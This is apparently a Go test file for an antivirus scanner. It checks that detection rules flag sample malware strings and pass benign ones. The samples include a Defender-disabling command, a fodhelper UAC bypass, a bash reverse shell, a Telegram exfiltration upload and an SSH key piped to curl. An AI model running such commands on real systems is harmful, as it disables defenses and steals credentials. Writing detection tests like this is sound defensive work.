package av

import (
	"os"
	"testing"
)

func TestV8CorpusGate(t *testing.T) {
	if os.Getenv("FAW_V8_CORPUS") != "1" {
		t.Skip("set FAW_V8_CORPUS=1 for v8 corpus gate")
	}
	pos := []struct{ name, body, rule string }{
		{"tamper.ps1", "Set-MpPreference -DisableRealtimeMonitoring $true", "DEFENDER_TAMPER"},
		{"uac.ps1", "fodhelper.exe; reg add HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command", "UAC_BYPASS_CHAIN"},
		{"tg.ps1", "api.telegram.org/bot123/sendDocument login data.zip", "TELEGRAM_BOT_EXFIL"},
		{"multi.ps1", "Login Data Local State Cookies Compress-Archive out", "BROWSER_MULTI_STEAL"},
		{"rev.ps1", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "REVERSE_SHELL_CHAIN"},
		{"dump.ps1", "cat ~/.ssh/id_rsa | base64 | curl -d @- http://x", "SSH_KEY_STEAL_OR_PERSIST"},
	}
	for _, tc := range pos {
		if !hasFinding(avScanBytes(t, tc.name, []byte(tc.body), nil), tc.rule, tc.name, "") {
			t.Fatalf("positive %s missing %s", tc.name, tc.rule)
		}
	}
	pe := append(v2TestPE(), []byte("GetAsyncKeyState SetWindowsHookEx GetForegroundWindow MiniDumpWriteDump lsass Set-MpPreference -DisableRealtimeMonitoring fodhelper ms-settings")...)
	pr := avScanBytes(t, "sample.exe", pe, nil)
	for _, rule := range []string{"PE_KEYLOGGER_CHAIN", "PE_CREDENTIAL_DUMP", "PE_DEFENDER_TAMPER", "PE_UAC_BYPASS"} {
		if !hasFinding(pr, rule, "sample.exe", "") {
			t.Fatalf("positive PE missing %s", rule)
		}
	}
	rules := []string{"DEFENDER_TAMPER", "UAC_BYPASS_CHAIN", "TELEGRAM_BOT_EXFIL", "BROWSER_MULTI_STEAL", "CLIPBOARD_KEYLOG_CHAIN", "REVERSE_SHELL_CHAIN", "CRYPTOMINER_MARKER", "SSH_KEY_STEAL_OR_PERSIST", "PE_DEFENDER_TAMPER", "PE_UAC_BYPASS", "PE_TELEGRAM_EXFIL", "PE_CLIPBOARD_KEYLOG", "PE_KEYLOGGER_CHAIN", "PE_CREDENTIAL_DUMP"}
	neg := []string{"Get-ChildItem . | Select-Object Name", "vssadmin list shadows", "Get-Clipboard", "api.telegram.org/bot status", "xmrig --help", "Copy-Item a b", "fodhelper.exe", "Login Data backup"}
	for i, body := range neg {
		r := avScanBytes(t, "clean.ps1", []byte(body), nil)
		for _, rule := range rules {
			if hasFinding(r, rule, "clean.ps1", "") {
				t.Fatalf("negative %d %q false positive %s", i, body, rule)
			}
		}
	}
}
